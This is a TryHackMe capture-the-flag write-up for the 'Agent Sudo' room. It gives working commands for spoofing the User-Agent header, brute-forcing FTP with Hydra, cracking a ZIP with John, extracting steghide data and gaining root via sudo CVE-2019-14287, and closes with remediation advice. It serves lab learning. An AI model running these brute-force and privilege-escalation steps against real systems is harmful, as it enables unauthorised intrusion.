# Agent Sudo

- *Platform:* TryHackMe
- *Category:* Web / Steganography / Linux Privilege Escalation
- *Difficulty:* Easy
- *Topics:* HTTP User-Agent Spoofing, Hydra FTP Brute-Force, File Carving (binwalk), ZIP Cracking (zip2john), AES ZIP Extraction (7z), Base64 Decoding, Steganography (steghide), Sudo CVE-2019-14287

---

## 🎯 Objective
Enumerate the target web server, bypass User-Agent based access control, gain FTP access via brute-forcing, extract hidden files and credentials using file carving and steganography, obtain SSH access as james, and escalate privileges to root.

---

## 🔍 1. Enumeration

### Nmap Scan
bash
nmap -sC -sV -p 21,22,80 <TARGET_IP>


*Open Ports:*
- 21/tcp — vsftpd 3.0.3 (FTP)
- 22/tcp — OpenSSH 7.6p1 (SSH)
- 80/tcp — Apache httpd 2.4.29 — Title: Announcement

---

## 💥 2. Exploitation Chain

### Step 1: Web Enumeration & User-Agent Spoofing
Viewing the page source (Ctrl+U) on http://<TARGET_IP>/ revealed:
html
Use your own <b>codename</b> as user-agent to access the site.
From, Agent R


The server checks the HTTP User-Agent header. Testing letters A–Y with curl:
bash
curl -i -s -A "C" http://<TARGET_IP>/

Returned a 302 Found redirect:
http
Location: agent_C_attention.php


Following the redirect with -L:
bash
curl -L -s -A "C" http://<TARGET_IP>/

Revealed a message addressed to *chris* (Agent C), mentioning that his password is weak and referencing *Agent J*.

---

### Step 2: FTP Brute-Force (Hydra)
Using the discovered username chris and the rockyou.txt wordlist:
bash
hydra -l chris -P ~/rockyou.txt ftp://<TARGET_IP>

Cracked the FTP password: <PASSWORD> (dictionary word).

Logged in via FTP and downloaded three files:
bash
ftp <TARGET_IP>
# login as chris
ls
get To_agentJ.txt
get cute-alien.jpg
get cutie.png
exit


To_agentJ.txt hinted that the photos are "fake" and contain hidden data/credentials inside.

---

### Step 3: File Carving (binwalk) & ZIP Cracking
Checked cutie.png for embedded files:
bash
binwalk cutie.png

Found an appended encrypted ZIP archive (8702.zip containing To_agentR.txt).

Extracted embedded files:
bash
binwalk -e cutie.png
cd _cutie.png.extracted


Converted the ZIP password hash with zip2john and cracked it with John:
bash
zip2john 8702.zip > zip_hash.txt
john --wordlist=~/rockyou.txt zip_hash.txt

Recovered ZIP password: <ZIP_PASSWORD>.

Extracted the AES-encrypted ZIP using 7z (unzip fails on PK compat v5.1):
bash
7z x 8702.zip -p<ZIP_PASSWORD>
cat To_agentR.txt


To_agentR.txt contained the Base64 string:
text
QXJlYTUx

Decoded it:
bash
echo "QXJlYTUx" | base64 -d
# Output: Area51


---

### Step 4: Steganography (steghide)
Used the decoded passphrase Area51 to extract hidden data from cute-alien.jpg:
bash
steghide extract -sf cute-alien.jpg
# Enter passphrase: Area51
cat message.txt

The extracted message provided James's SSH password: <REDACTED>.

---

### Step 5: SSH Access & User Flag
Logged in as james:
bash
sshpass -p '<REDACTED>' ssh -o StrictHostKeyChecking=no james@<TARGET_IP>


Enumerated James's home directory and read the flag:
bash
ls -la
cat user_flag.txt

- *User Flag:* <REDACTED>
- Also noted image file Alien_autopsy.jpg → incident name: *Roswell alien autopsy*

---

### Step 6: Privilege Escalation (CVE-2019-14287)
Checked sudo permissions:
bash
sudo -l

Output:
text
(ALL, !root) /bin/bash


Because !root blocks running bash as root directly, we exploited *CVE-2019-14287* (sudo < 1.8.28 UID wrap-around bug) using UID -1 (which wraps to 0 / root):
bash
sudo -u#-1 /bin/bash
id
cat /root/root.txt

- *Root Flag:* <REDACTED>
- *Bonus (Agent R):* DesKel

---

## 🛡️ 4. Remediation
- Never rely on client-controlled HTTP headers (User-Agent) for access control.
- Enforce strong password policies and MFA; block weak dictionary passwords.
- Avoid storing credentials inside public FTP shares or hidden files.
- Update sudo to version *1.8.28+* and avoid (ALL, !root) negation rules.
- Scan/restrict outbound or shared files for steganography/embedded archives in sensitive environments.

---

## 🧠 Key Takeaways
- User-Agent spoofing with curl -A bypasses weak header-based checks; inspect redirects with curl -i and follow with -L.
- binwalk carves appended files (ZIP in PNG), while steghide extracts passphrase-protected data hidden inside image pixels.
- Base64 is encoding, not encryption.
- 7z handles AES-encrypted ZIP archives that standard unzip cannot.
- Always check sudo -l and sudo version for known CVEs like CVE-2019-14287.
